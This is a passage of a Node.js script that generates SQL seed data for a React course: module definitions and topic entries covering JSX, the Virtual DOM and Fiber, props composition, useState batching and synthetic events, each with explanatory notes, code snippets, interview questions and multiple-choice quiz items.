/**
 * generate_react_curriculum.js
 *
 * Generates `react_curriculum_data.sql` for Subject ID 3 ("React", slug "react"):
 *   - 5 Modules (IDs 23..27)
 *   - 20 Comprehensive Topics (IDs 301..320)
 *   - 20 Authentic 13-Section Canonical Notes (is_approved = 1)
 *   - 80 Curated Interview Questions (4 per topic: BEGINNER, INTERMEDIATE, ADVANCED, Tricky, APPROVED)
 *   - 20 Topic Quizzes + 80 Randomized 4-Option MCQs with Verified Answers (APPROVED)
 */

const fs = require('fs');
const path = require('path');

function esc(str) {
  if (str === null || str === undefined) return 'NULL';
  return "'" + String(str).replace(/\\/g, '\\\\').replace(/'/g, "\\'").replace(/\0/g, '\\0') + "'";
}

const MODULES = [
  { id: 23, title: 'Module 1: React Architecture, JSX & Virtual DOM', slug: 'react-architecture-jsx-vdom', description: 'Declarative UI model, JSX compilation, Virtual DOM diffing, Fiber reconciliation, and component composition patterns.', order: 1 },
  { id: 24, title: 'Module 2: State Management & Core Hooks', slug: 'react-state-core-hooks', description: 'useState batching mechanics, synthetic events, controlled forms, useEffect lifecycles, cleanup functions, and useRef.', order: 2 },
  { id: 25, title: 'Module 3: Advanced Hooks, Context & Reducers', slug: 'react-advanced-hooks-context', description: 'useReducer state machines, Context API provider optimization, custom reusable hooks, useLayoutEffect, and React 18 concurrency.', order: 3 },
  { id: 26, title: 'Module 4: Performance Optimization & React Router v6', slug: 'react-performance-routing', description: 'Memoization trade-offs (React.memo, useMemo, useCallback), code splitting, Suspense, list keys, and client-side routing.', order: 4 },
  { id: 27, title: 'Module 5: API Integration, Architecture & Production Patterns', slug: 'react-data-production', description: 'AbortController fetch patterns, Error Boundaries, global state architecture comparisons, XSS security, and React testing.', order: 5 }
];

const TOPICS = [
  // MODULE 1 (23)
  {
    id: 301, moduleId: 23, order: 1, difficulty: 'Beginner',
    title: 'React Architecture & Declarative UI', slug: 'react-architecture-declarative-ui',
    summary: 'How React replaces imperative DOM mutations with a declarative component-driven UI tree synchronized across renders.',
    definition: 'React is a declarative, component-based JavaScript library for building interactive user interfaces where UI is expressed as a pure function of state: UI = f(state).',
    simpleExplanation: 'Instead of manually grabbing DOM elements (document.getElementById) and imperatively commanding step-by-step updates, you declare what the UI should look like for a given state and React calculates the minimal DOM mutations needed.',
    whyNeeded: 'Imperative DOM manipulation becomes error-prone as state transitions multiply, leading to stale DOM state, layout thrashing, and tangled spaghetti event handlers.',
    howItWorks: 'Components return lightweight plain-object descriptions of UI (React elements). When state changes, React triggers a render pass, computes differences against the prior tree, and commits batched updates cleanly to the host DOM.',
    importantConcepts: '• UI as a function of state: UI = f(state).\n• Unidirectional Data Flow: parent components pass read-only props down while events/callbacks bubble up.\n• Component Isolation: co-locating markup, state, and interaction logic.\n• Platform Agnostic Core: react defines trees while renderers (react-dom, react-native) target specific hosts.',
    realWorldExamples: 'A live dashboard filters 500 metrics cards by status badge without manually toggling CSS classes on 500 DOM nodes; changing filter state re-declares the filtered slice.',
    codeExample: `import { useState } from 'react';

export function StatusBanner() {
  const [online, setOnline] = useState(true);
  return (
    <div className={online ? 'badge-success' : 'badge-offline'}>
      <span>{online ? 'System Online' : 'System Offline'}</span>
      <button onClick={() => setOnline((prev) => !prev)}>Toggle</button>
    </div>
  );
}`,
    internalWorking: 'React separates rendering (pure calculation of React element trees in JavaScript memory) from committing (applying changes to the browser DOM via react-dom).',
    prosCons: 'Advantages: Predictable UI, modular reuse, testable components.\nTrade-offs: Requires build tooling for JSX and introduces library bundle overhead.',
    differences: 'Declarative React vs Imperative Vanilla JS: Declarative declares target state (React diffs DOM); Imperative mutates nodes step-by-step (appendChild, classList.toggle).',
    trickyQuestions: 'Q: Is React a framework or a library?\nA: React itself is a UI rendering library focused on the view layer; routing, data fetching, and state libraries compose around it.\nQ: Does calling a state setter always mutate the DOM immediately?\nA: No; React schedules renders asynchronously and only touches DOM nodes that actually changed.',
    interviewAnswer: 'React models the UI declaratively as UI = f(state) with unidirectional data flow. Instead of manual DOM mutations, components describe UI for the current state and React efficiently reconciles and commits only minimal DOM changes.',
    revisionPoints: '• UI = f(state) declarative paradigm\n• Unidirectional top-down props flow\n• Render phase vs Commit phase separation',
    qa: [
      { diff: 'BEGINNER', q: 'What does it mean that React is declarative rather than imperative?', sa: 'You describe what the UI should look like for the current state, and React handles the DOM updates.', d: 'In imperative code you manually query and mutate DOM nodes on every event. In declarative React you express UI as f(state) and let React compute and apply transitions.', rw: 'A notification badge showing count > 0 ? count : hidden without manual DOM removal.', mt: 'Imperative = HOW step-by-step; Declarative = WHAT final state.' },
      { diff: 'INTERMEDIATE', q: 'Explain unidirectional data flow in React and why it prevents bugs.', sa: 'Props flow strictly parent-to-child while state updates travel upward via callback handlers.', d: 'Because child components cannot mutate parent state directly, there is always a single source of truth, making debugging state changes linear and predictable.', rw: 'A search input notifying a parent filter list via onSearchChange.', mt: 'Data Down, Events Up (DDEU).' },
      { diff: 'ADVANCED', q: 'How does separating the React core from renderers like react-dom benefit architecture?', sa: 'React reconciles abstract element trees independently of host platform APIs.', d: 'The react package manages hooks and element descriptors, while react-dom and react-native implement host config methods to create, update, and remove native nodes.', rw: 'Sharing custom state hooks between a React web dashboard and a React Native mobile app.', mt: 'Core = Brain (Reconciler); Renderer = Hands (DOM/Native).' },
      { diff: 'TRICKY', q: 'Why does React avoid two-way data binding by default?', sa: 'Explicit event handlers make state mutations traceable and avoid hidden cascading update loops.', d: 'Two-way implicit bindings can cause unpredictable cascade mutations across components. React enforces explicit value + onChange pairs so state changes are auditable.', rw: 'Controlled <input value={name} onChange={e => setName(e.target.value)} />.', mt: 'Explicit > Implicit for large state graphs.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'In React architecture, which equation best summarizes how views stay synchronized with application data?', opts: ['UI = f(state)', 'DOM = f(events) + mutators', 'HTML = CSS(props)', 'State = DOM.querySelectorAll()'], ans: 0, exp: 'React expresses the UI declaratively as a pure function of component state and props.' },
      { diff: 'INTERMEDIATE', q: 'What happens to child components if they attempt to reassign a prop received from a parent?', opts: ['Parent state updates automatically', 'React triggers a silent two-way sync', 'Props are read-only and mutating throws in strict mode', 'Browser repaints the entire page'], ans: 2, exp: 'React enforces unidirectional data flow; props are immutable inputs.' },
      { diff: 'INTERMEDIATE', q: 'Which separation allows React to target both web browsers and mobile native views?', opts: ['HTML vs CSS parsers', 'Abstract React core reconciler vs host renderers (react-dom / react-native)', 'Webpack vs Vite compilers', 'Redux vs Context'], ans: 1, exp: 'React separates tree reconciliation in core from host platform mutations inside renderers.' },
      { diff: 'ADVANCED', q: 'When state updates inside a React event handler, when does the real browser DOM mutate?', opts: ['Synchronously on the line before setState finishes', 'After the Render phase calculates diffs and React enters the Commit phase', 'Only after window.onload fires', 'During Babel transpilation'], ans: 1, exp: 'React first computes elements in the render phase, then applies minimal mutations during commit.' }
    ]
  },
  {
    id: 302, moduleId: 23, order: 2, difficulty: 'Beginner',
    title: 'JSX Transpilation & React.createElement', slug: 'jsx-transpilation-createelement',
    summary: 'How JSX syntax compiles via Babel/SWC into jsx() / React.createElement calls returning plain Virtual DOM descriptor objects.',
    definition: 'JSX (JavaScript XML) is a syntax extension that lets developers write HTML-like markup inside JavaScript files, compiled at build time into React element factory calls.',
    simpleExplanation: 'Browsers cannot run JSX natively. A build tool like Vite (esbuild/SWC) or Babel converts <h1 className="title">Hi</h1> into jsx("h1", { className: "title", children: "Hi" }).',
    whyNeeded: 'Writing nested React.createElement calls manually for full layouts is unreadable and hard to maintain; JSX combines markup ergonomics with full JavaScript expression power.',
    howItWorks: 'The classic runtime transforms JSX to React.createElement(type, props, ...children). React 17+ introduced the automatic JSX runtime (react/jsx-runtime), calling _jsx(type, config) without requiring import React in every file.',
    importantConcepts: '• JSX expressions ({}) accept any valid JS expression (ternary, map, function call), not statements like if/for.\n• Capitalized tags compile to component references; lowercase tags compile to strings ("div").\n• React Fragments (<></>) group sibling elements without emitting extra wrapper DOM nodes.\n• Automatic string escaping prevents accidental HTML injection.',
    realWorldExamples: 'Conditional rendering {isAdmin && <AdminPanel />} or rendering table rows without wrapping extra <div> tags inside <tbody> using React.Fragment.',
    codeExample: `// JSX Source:
const card = <button className="btn-navy" disabled={false}>Save</button>;

// Compiled Output (Automatic JSX Runtime - React 17+):
import { jsx as _jsx } from 'react/jsx-runtime';
const cardCompiled = _jsx('button', { className: 'btn-navy', disabled: false, children: 'Save' });`,
    internalWorking: 'The jsx() factory returns an immutable plain JS object with $$typeof: Symbol.for("react.element"), type, key, ref, and props.',
    prosCons: 'Advantages: Compile-time syntax checks, co-located UI + JS expressions, XSS-safe default escaping.\nTrade-offs: Requires transpiler step; reserved JS words require className and htmlFor.',
    differences: 'Classic JSX Transform vs Automatic Runtime: Classic calls React.createElement (requires React in scope); Automatic imports _jsx from react/jsx-runtime automatically.',
    trickyQuestions: 'Q: Why does a custom React component name MUST start with an uppercase letter?\nA: Lowercase names are compiled as string literals ("mybutton") treated as HTML tags, whereas Uppercase resolves to the imported JS function/class identifier.\nQ: Why must JSX expressions return one root node?\nA: Functions can only return a single value expression; use Fragments (<></>) to wrap siblings.',
    interviewAnswer: 'JSX is syntactic sugar compiled by Babel or Vite/esbuild into jsx() or React.createElement() calls producing plain React element objects tagged with Symbol.for("react.element"). Components start uppercase so the compiler passes references rather than HTML tag strings.',
    revisionPoints: '• JSX compiles at build time, not browser runtime\n• Uppercase = JS identifier; Lowercase = DOM tag string\n• React 17+ jsx-runtime omits mandatory React import',
    qa: [
      { diff: 'BEGINNER', q: 'Why do we write className instead of class in JSX?', sa: 'Because class is a reserved JavaScript keyword and JSX compiles directly to JavaScript.', d: 'Since JSX transpiles to JS object properties, using JavaScript property naming (className, htmlFor) aligns with DOM element properties and avoids JS syntax conflicts.', rw: '<label htmlFor="email" className="form-label">Email</label>.', mt: 'JSX is JS in disguise -> use DOM camelCase props.' },
      { diff: 'INTERMEDIATE', q: 'What happens if you name a React component <navbar /> in lowercase?', sa: 'The JSX compiler emits a string "navbar", rendering an unknown custom HTML element instead of your component.', d: 'JSX differentiates host elements from user components solely by capitalization of the opening identifier.', rw: '<Navbar /> executes Navbar(props); <navbar /> outputs <navbar></navbar> HTML tag.', mt: 'Capital = Component; Lower = Literal tag.' },
      { diff: 'ADVANCED', q: 'What is the purpose of $$typeof: Symbol.for("react.element") on compiled JSX objects?', sa: 'It protects against JSON-injection XSS attacks because Symbols cannot be serialized inside JSON payloads.', d: 'If an attacker sends spoofed JSON shaped like { type: "script", props: ... }, React rejects rendering it unless $$typeof matches the runtime Symbol.', rw: 'Parsing untrusted JSON into UI props fails Symbol verification.', mt: 'JSON cannot forge a JS Symbol.' },
      { diff: 'TRICKY', q: 'Can you use an if-else statement directly inside {} in JSX?', sa: 'No; {} only evaluates expressions that return a value, so use ternaries (? :) or logical && or compute before return.', d: 'React.createElement arguments must be expressions resolving to values; statements like if or for loops are invalid function arguments.', rw: '{isLoading ? <Spinner /> : <Table />} instead of {if (isLoading) ...}.', mt: 'Inside {} = Expression ONLY, not Statements.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'What does a React build tool compile JSX syntax into?', opts: ['Raw SQL queries', 'Plain JavaScript calls like jsx() or React.createElement()', 'CSS Grid stylesheets', 'WebAssembly binaries'], ans: 1, exp: 'JSX compiles at build time into React element factory function calls.' },
      { diff: 'INTERMEDIATE', q: 'Which JSX syntax lets a component return adjacent sibling elements without adding an extra wrapper node to the DOM?', opts: ['<div>...</div>', '<Wrapper>...</Wrapper>', '<>...</> (React Fragment)', '<span hidden>...</span>'], ans: 2, exp: 'React Fragments group siblings cleanly with zero extra DOM markup.' },
      { diff: 'ADVANCED', q: 'Why does React tag every created element object with $$typeof: Symbol.for("react.element")?', opts: ['To speed up CSS flexbox rendering', 'To prevent spoofed JSON objects from being rendered as fake React elements (XSS defense)', 'To serialize components into localStorage', 'To enable TypeScript decorators'], ans: 1, exp: 'Because JSON payloads cannot express Symbols, $$typeof blocks forged element objects.' },
      { diff: 'TRICKY', q: 'Why did React 17+ allow omitting "import React from \'react\'" in JSX files?', opts: ['Browsers now execute JSX natively without builds', 'The automatic JSX runtime injects imports from react/jsx-runtime automatically', 'Hooks replaced React elements', 'Vite disables React imports'], ans: 1, exp: 'The automatic JSX transform automatically imports _jsx from react/jsx-runtime.' }
    ]
  },
  {
    id: 303, moduleId: 23, order: 3, difficulty: 'Intermediate',
    title: 'Virtual DOM, Reconciliation & Fiber Engine', slug: 'virtual-dom-reconciliation-fiber',
    summary: 'How React compares element trees in O(n) heuristics and uses Fiber linked lists for interruptible priority-based rendering.',
    definition: 'Reconciliation is Reacts diffing algorithm for deciding what changed between renders, powered since React 16 by the Fiber architecture using linked-list work units.',
    simpleExplanation: 'Updating real browser DOM layout/paint is slow. React builds a lightweight in-memory tree, diffs old vs new using heuristics, and Fiber splits rendering work into small interruptible slices so urgent typing never freezes.',
    whyNeeded: 'Classic naive tree diffing takes O(n^3) time, which would stall UIs with thousands of elements. Reacts stack reconciler prior to v16 could not pause long renders, dropping animation frames.',
    howItWorks: '1) Different element types tear down the old subtree cleanly. 2) Same element types retain the DOM node and patch only modified attributes. 3) Sibling lists match items by stable keys. Fiber maintains current vs workInProgress double-buffered trees connected by child, sibling, and return pointers.',
    importantConcepts: '• O(n) diffing heuristics: compare only same tree levels and match siblings via unique keys.\n• Two-phase architecture: Render phase (interruptible, pure) vs Commit phase (synchronous, DOM effects).\n• Double Buffering: current tree represents screen UI while workInProgress prepares the next frame.\n• Priority Lanes: high-priority input events interrupt low-priority background transitions.',
    realWorldExamples: 'Typing into a filter input while a 2,000-row chart updates stays smooth because input events preempt low-priority work in Fiber.',
    codeExample: `// Stable key preserves state & avoids unnecessary node teardown
{items.map((item) => (
  <UserRow key={item.id} name={item.name} active={item.active} />
))}`,
    internalWorking: 'Each Fiber node is a JS object holding stateNode, memoizedState (hooks linked list), pendingProps, lanes, child, sibling, and return pointers.',
    prosCons: 'Advantages: Interruptible scheduling, double-buffered consistency, O(n) practical diffing.\nTrade-offs: Render functions must remain pure because React may invoke or discard incomplete render passes.',
    differences: 'Virtual DOM vs Real DOM: Virtual DOM is lightweight plain JS objects in heap memory; Real DOM carries browser layout, CSSOM, and paint overhead.',
    trickyQuestions: 'Q: Is Reacts Virtual DOM faster than any possible raw DOM code?\nA: Not strictly faster than hand-tuned surgical vanilla JS for a tiny node, but dramatically faster and safer than naive innerHTML rebuilds in complex apps.\nQ: Why must render functions avoid side effects?\nA: Fiber may pause, restart, or abort the Render phase before Commit.',
    interviewAnswer: 'React achieves O(n) reconciliation by assuming different element types produce different trees and matching list children via keys. Its Fiber engine models components as linked-list fibers with double-buffered trees, splitting pure Render work from synchronous Commit mutations.',
    revisionPoints: '• Same type = patch props; Different type = unmount & remount\n• Fiber uses child / sibling / return linked-list pointers\n• Render phase = pure & interruptible; Commit = synchronous',
    qa: [
      { diff: 'BEGINNER', q: 'What two assumptions make React reconciliation O(n) instead of O(n^3)?', sa: 'Different element types produce different trees, and developer-supplied keys identify stable siblings.', d: 'React never compares nodes across unrelated subtrees or depths; changing <div> to <span> destroys the subtree cleanly, and lists rely on keys.', rw: 'Switching <Card> to <Modal> unmounts Card cleanly rather than trying to morph attributes.', mt: 'Different Type = Tear Down; Same List = Use Keys.' },
      { diff: 'INTERMEDIATE', q: 'Why must a React component render body be free of side effects?', sa: 'React Fiber can pause, abort, or re-invoke the Render phase multiple times before committing.', d: 'In StrictMode and Concurrent React, render may run multiple times without committing to the DOM, so mutations or API calls in render cause leaks and duplicates.', rw: 'Running fetch() directly in component body vs inside useEffect.', mt: 'Render = Pure calculation; Effects belong in Commit/Handlers.' },
      { diff: 'ADVANCED', q: 'Explain double buffering in the React Fiber engine.', sa: 'React maintains a "current" Fiber tree for what is on screen and builds updates on a "workInProgress" tree, swapping pointers atomically at Commit.', d: 'Each Fiber links to its counterpart via the alternate pointer. If a render is interrupted or discarded, the live UI remains completely consistent.', rw: 'Updating complex state without flashing half-rendered UI frames.', mt: 'current <-> alternate <-> workInProgress.' },
      { diff: 'TRICKY', q: 'What happens to child hook state if a parent changes an elements key prop?', sa: 'Changing a key forces React to treat it as a brand-new instance, unmounting the old component and resetting all state.', d: 'React uses type + key identity during reconciliation. Changing key triggers cleanup and fresh mount.', rw: '<EditForm key={selectedUser.id} /> intentionally resets form state when switching users.', mt: 'New key = Fresh component birth.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'During reconciliation, what does React do when a parent changes from <div> to <section>?', opts: ['Keeps all child DOM nodes and renames the tag', 'Unmounts the old <div> subtree cleanly and mounts a fresh <section> subtree', 'Throws a RuntimeError', 'Ignores the change'], ans: 1, exp: 'Different element types trigger full teardown and remount of the subtree.' },
      { diff: 'INTERMEDIATE', q: 'Which phase of React Fiber is synchronous and cannot be interrupted so the DOM stays consistent?', opts: ['Render / Reconciliation phase', 'Commit phase', 'Babel JSX transpilation phase', 'Lazy import prefetch'], ans: 1, exp: 'The Commit phase applies real DOM mutations and runs layout effects synchronously.' },
      { diff: 'ADVANCED', q: 'What data structure allows React Fiber to pause and resume traversal without a deep JS call stack?', opts: ['Doubly-nested SQL tables', 'A singly linked list tree with child, sibling, and return pointers on each Fiber node', 'A fixed-size ArrayDeque of HTML strings', 'Web Worker message queues'], ans: 1, exp: 'Fiber represents the component tree as linked work units with child, sibling, and return pointers.' },
      { diff: 'TRICKY', q: 'Why is changing the key prop on <ProfileForm key={userId} /> considered a clean React pattern?', opts: ['It bypasses React strict mode', 'It resets internal form state automatically whenever userId changes', 'It encrypts form data', 'It caches CSS styles'], ans: 1, exp: 'A new key destroys the previous component instance state cleanly.' }
    ]
  },
  {
    id: 304, moduleId: 23, order: 4, difficulty: 'Beginner',
    title: 'Components, Props & Composition Patterns', slug: 'components-props-composition',
    summary: 'Designing reusable functional components, children composition, render slots, and avoiding deep prop drilling.',
    definition: 'Components are composable, reusable UI units accepting a read-only props object (including special children markup) and returning React elements.',
    simpleExplanation: 'Think of components like LEGO bricks: props customize each brick (color, label), while children and slot props let container cards wrap arbitrary nested components cleanly.',
    whyNeeded: 'Monolithic 1,000-line pages become impossible to test or reuse. Composition avoids rigid inheritance hierarchies and eliminates deep prop drilling through intermediate components.',
    howItWorks: 'React passes a single object argument (props) into functional components. Whatever JSX sits between opening and closing tags (<Card><Chart /></Card>) becomes props.children.',
    importantConcepts: '• Pure Props Rule: never mutate props inside a child component.\n• children & Named Slots: pass JSX via children, header, or footer props.\n• Component Specialization: <DangerButton> wrapping base <Button>.\n• Avoid Inheritance: React recommends composition instead of extending classes.',
    realWorldExamples: 'Layout shells like <Modal footer={<SaveButtons />}><FormBody /></Modal> decouple the modal backdrop/animation from whatever form sits inside.',
    codeExample: `export function Panel({ title, actionSlot, children }) {
  return (
    <section className="panel-card">
      <header className="d-flex justify-content-between">
        <h3>{title}</h3>
        <div>{actionSlot}</div>
      </header>
      <div className="panel-body">{children}</div>
    </section>
  );
}`,
    internalWorking: 'Component composition simply passes pre-created React element objects as props down the tree, allowing container components to re-render without forcing memoized slot elements to re-compute.',
    prosCons: 'Advantages: Zero inheritance coupling, natural children optimization, high reuse.\nTrade-offs: Excessive wrapper nesting ("wrapper hell") if over-abstracted.',
    differences: 'Composition (children/slots) vs Prop Drilling: Passing pre-built JSX via children lets top parents inject components directly, skipping intermediate layers that otherwise forward 5+ props.',
    trickyQuestions: 'Q: Why does passing {children} often prevent unnecessary child re-renders when a wrapper state changes?\nA: Because the children JSX element object was created in the parent scope, its object reference stays identical when only wrapper state changes.\nQ: Should you define a component function inside another components body?\nA: Never—every parent re-render creates a new function reference, causing React to unmount and remount the child every render!',
    interviewAnswer: 'React favors composition over inheritance using read-only props, children, and JSX slot props. Composition avoids prop drilling and prevents wasted child re-renders because children element references originate in the outer parent scope.',
    revisionPoints: '• Never define components inside another component body\n• Use children & named JSX slots to beat prop drilling\n• Props are strictly immutable read-only inputs',
    qa: [
      { diff: 'BEGINNER', q: 'What is the special children prop in React?', sa: 'It represents whatever JSX or text is nested between a components opening and closing tags.', d: 'React automatically assigns nested content to props.children so container components like Card, Layout, or Modal can wrap arbitrary UI.', rw: '<Card><h2>Title</h2></Card> passes <h2>Title</h2> as props.children.', mt: 'Tag interior = props.children.' },
      { diff: 'INTERMEDIATE', q: 'Why should you NEVER declare a child component function inside another component?', sa: 'Every render creates a brand-new function identity, forcing React to unmount/remount the child and wipe its state.', d: 'Reconciliation checks element.type by reference (===). A nested declaration fails reference equality on every parent render.', rw: 'Typing in an input inside a nested-declared SubInput loses cursor focus after every keystroke.', mt: 'Nested component declaration = constant remount & lost focus.' },
      { diff: 'ADVANCED', q: 'How does component composition solve prop drilling better than immediately reaching for Context?', sa: 'Passing ready-made JSX children lets the top component wire state directly to leaf components without intermediate wrappers knowing about those props.', d: 'Intermediate layout wrappers only render {children} and stay decoupled and unaffected.', rw: '<PageSidebar userSlot={<UserAvatar user={user} />} />.', mt: 'Pass the component itself instead of 6 forwarding props.' },
      { diff: 'TRICKY', q: 'Why does changing state inside <ScrollWrapper>{children}</ScrollWrapper> not re-render children?', sa: 'Because children was created by the parent, its element object reference (===) stays unchanged when ScrollWrapper re-renders.', d: 'React checks oldElement === newElement during reconciliation and bails out of re-rendering that subtree.', rw: 'Tracking scrollY in a wrapper around an expensive <HeavyChart />.', mt: 'Same element ref in React = automatic bailout.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'How does JSX content placed between <Modal> and </Modal> arrive inside the Modal component?', opts: ['As props.body', 'As props.children', 'As window.innerContent', 'Via useContext automatically'], ans: 1, exp: 'React places nested JSX content into props.children.' },
      { diff: 'INTERMEDIATE', q: 'What severe bug occurs if ComponentB is declared inside ComponentAs render function?', opts: ['Compile-time TypeError', 'Every render of ComponentA unmounts and remounts ComponentB, wiping its local state and focus', 'CSS modules stop loading', 'Infinite Webpack loops'], ans: 1, exp: 'A new function type reference on every render causes React to tear down and recreate the child subtree.' },
      { diff: 'ADVANCED', q: 'Why does moving scroll-position state into <MouseTracker>{children}</MouseTracker> keep {children} from re-rendering?', opts: ['Because children runs in a Web Worker', 'Because the parent created the children element before the state change, so its reference stays identical (===)', 'Because JSX compiles children to raw strings', 'Because React freezes state in wrappers'], ans: 1, exp: 'Unchanged React element references allow React reconciliation to bail out early.' },
      { diff: 'TRICKY', q: 'Which pattern is officially recommended by React to share UI structure without class inheritance?', opts: ['Multi-level ES6 class extends hierarchies', 'Composition via props, children, and slot props', 'Global document.write injection', 'Mutating React.prototype'], ans: 1, exp: 'React relies on composition with props and children rather than class inheritance.' }
    ]
  },

  // MODULE 2 (24)
  {
    id: 305, moduleId: 24, order: 5, difficulty: 'Intermediate',
    title: 'useState Internals, Batching & Immutability', slug: 'usestate-internals-batching-immutability',
    summary: 'How React queues hook updates as snapshots, React 18 automatic batching, functional updaters, and immutable state updates.',
    definition: 'useState is a built-in React Hook that attaches persistent reactive state to a functional component Fiber node, triggering re-renders when state changes via Object.is comparison.',
    simpleExplanation: 'State in a render acts like a frozen snapshot for that frame. Calling setCount(c + 1) three times uses the same old snapshot; calling setCount(prev => prev + 1) queues updates sequentially on the latest value.',
    whyNeeded: 'Functional components do not have instance fields like class this.state; hooks give functions isolated persistent memory across renders without recreating DOM nodes.',
    howItWorks: 'React stores hooks in a singly linked list (fiber.memoizedState) ordered strictly by call order. React 18 batches all setState calls—even inside promises, setTimeout, and native events—into one single re-render.',
    importantConcepts: '• State as a Snapshot: state variables stay constant within a single render closure.\n• Functional Updater: setItems(prev => [...prev, item]) prevents stale closure bugs.\n• Immutability Requirement: React checks Object.is(prev, next); mutating arrays/objects in place keeps the same reference and skips re-rendering.\n• Lazy Initialization: useState(() => expensiveParse()) runs only on mount.',
    realWorldExamples: 'Adding a new item to a shopping cart cleanly with setCart(prev => [...prev, newItem]) rather than cart.push(newItem).',
    codeExample: `const [items, setItems] = useState(() => JSON.parse(localStorage.getItem('cart') || '[]'));

function addThree() {
  setItems((prev) => [...prev, 'itemA']);
  setItems((prev) => [...prev, 'itemB']); // Batched into 1 render in React 18
}`,
    internalWorking: 'Calling setState enqueues an update object on the hooks pending queue and schedules a Fiber lane update; next render replays the queue to compute new state.',
    prosCons: 'Advantages: Automatic batching reduces wasted renders, lazy initializer avoids startup work.\nTrade-offs: Hook call order must never be conditional; mutating nested objects silently breaks updates.',
    differences: 'Direct setState(val) vs Updater setState(fn): Direct captures closure snapshot; Updater receives guaranteed latest queued value.',
    trickyQuestions: 'Q: Why does calling console.log(count) right after setCount(count + 1) print the OLD value?\nA: setCount schedules a future render; the current renders closure holds the old snapshot.\nQ: Why can Hooks never be called inside if-statements or loops?\nA: React maps hooks strictly by array/linked-list call index across renders.',
    interviewAnswer: 'useState stores state on the components Fiber memoizedState linked list, compared by Object.is reference equality, requiring immutable updates. React 18 automatically batches state updates even inside async callbacks, and functional updaters prevent stale snapshot bugs.',
    revisionPoints: '• Object.is check means always pass a NEW array/object reference\n• Functional updater prev => ... avoids stale closures\n• Never call hooks conditionally (call-order linked list)',
    qa: [
      { diff: 'BEGINNER', q: 'Why does console.log(score) immediately after setScore(score + 10) print the old score?', sa: 'State behaves like a snapshot per render; setScore schedules a new render rather than mutating the local const.', d: 'The current event handler runs inside a closure referencing the renders snapshot value. The new value becomes visible in the next render execution.', rw: 'Calling setOpen(true); console.log(open) still logs false in that handler.', mt: 'State = Snapshot for this render frame.' },
      { diff: 'INTERMEDIATE', q: 'What happens if you write items.push(newItem); setItems(items);?', sa: 'React skips re-rendering because Object.is(items, items) is true (same array reference).', d: 'React relies on shallow reference comparison for performance rather than deep-cloning comparisons. Creating [...items, newItem] yields a new reference.', rw: 'Adding a todo item fails to appear on screen when array.push is used.', mt: 'Mutating same ref -> Object.is === true -> No Render.' },
      { diff: 'ADVANCED', q: 'What changed with state batching in React 18 compared to React 17?', sa: 'React 18 automatically batches state updates inside promises, setTimeout, and native listeners, not just React events.', d: 'In React 17, two setState calls inside fetch().then() caused two separate renders. React 18 root (createRoot) queues and flushes them as one render.', rw: 'setLoading(false); setUsers(data); inside an async fetch handler triggers 1 render.', mt: 'React 18 = Automatic Batching Everywhere.' },
      { diff: 'TRICKY', q: 'How do you prevent an expensive localStorage.getItem JSON.parse from re-running on every keystroke render?', sa: 'Pass an initializer function useState(() => parseFn()) instead of passing parseFn() directly.', d: 'Passing a value evaluates on every render even though React ignores it after mount. Passing a function reference causes React to call it only on initial mount.', rw: 'useState(() => computeHeavyDefaults()).', mt: 'useState(fn()) = runs every time; useState(fn) = runs once.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'If count starts at 0 and an onClick runs setCount(count + 1) three times sequentially, what is count after render?', opts: ['3', '1', '0', 'Throws an error'], ans: 1, exp: 'All three calls read the same snapshot (0) and set count to 1. Use prev => prev + 1 to reach 3.' },
      { diff: 'INTERMEDIATE', q: 'Why does React prohibit calling useState inside an if-statement or for-loop?', opts: ['JavaScript forbids functions inside if blocks', 'React identifies each hook solely by its consistent call-order index on the Fiber linked list', 'It causes CSS memory leaks', 'Babel rejects it as invalid HTML'], ans: 1, exp: 'Hooks rely on deterministic call order across renders to map Fiber memoizedState nodes.' },
      { diff: 'ADVANCED', q: 'What does React 18 createRoot do when setLoading(false) and setError("Oops") execute inside an async fetch callback?', opts: ['Renders twice synchronously', 'Batches both updates into a single re-render', 'Ignores setError', 'Requires flushSync'], ans: 1, exp: 'React 18 enables automatic batching inside promises, timeouts, and native handlers.' },
      { diff: 'TRICKY', q: 'What equality check does React use internally to decide if setState should bail out of re-rendering?', opts: ['JSON.stringify deep comparison', 'Object.is(prevState, nextState)', 'typeof comparison', 'Array.prototype.every'], ans: 1, exp: 'React checks reference/value equality using Object.is.' }
    ]
  },
  {
    id: 306, moduleId: 24, order: 6, difficulty: 'Beginner',
    title: 'Synthetic Events & Controlled vs Uncontrolled Inputs', slug: 'synthetic-events-controlled-inputs',
    summary: 'How React normalizes browser DOM events with root delegation and contrasts React-controlled form state vs DOM refs.',
    definition: 'SyntheticEvent is Reacts cross-browser wrapper around native DOM events, while controlled inputs synchronize their DOM value directly to React state via value and onChange.',
    simpleExplanation: 'React attaches one delegated event listener per event type at the root container instead of on every button. Controlled inputs have React state as the single boss; uncontrolled inputs let the DOM hold the value via useRef.',
    whyNeeded: 'Attaching hundreds of native listeners wastes memory and exhibits cross-browser quirks. Controlled inputs unlock instant validation, formatting, and button-disable logic.',
    howItWorks: 'Since React 17, event listeners attach to the root DOM container (createRoot node) rather than document. React wraps native events in SyntheticEvent objects supporting stopPropagation() and preventDefault(). Controlled inputs supply value + onChange.',
    importantConcepts: '• Event Delegation: listeners attach at the root container (React 17+) instead of individual nodes or document.\n• Controlled Component: React state owns value (`value={text}`, `onChange=...`).\n• Uncontrolled Component: DOM owns value, read via `useRef` or FormData on submit (`defaultValue`).\n• File `<input type="file">` is always uncontrolled due to browser security.',
    realWorldExamples: 'A login form disables the Submit button in real time when email fails regex validation (controlled), whereas a quick search submit reads new FormData(e.currentTarget) (uncontrolled).',
    codeExample: `// Controlled input with instant normalization
const [email, setEmail] = useState('');
<input
  type="email"
  value={email}
  onChange={(e) => setEmail(e.target.value.trim().toLowerCase())}
/>`,
    internalWorking: 'During event capture/bubble, React intercepts the event at the root, walks Fiber ancestors upward to execute JSX callbacks in React tree order (even across React Portals!).',
    prosCons: 'Advantages: Instant validation/masking (controlled), lightweight DOM (uncontrolled).\nTrade-offs: Controlled re-renders the component on every keystroke if not isolated.',
    differences: 'React 16 vs React 17+ Delegation: React 16 attached listeners to document; React 17+ attaches to the root container so multiple React trees/microfrontends stop colliding.',
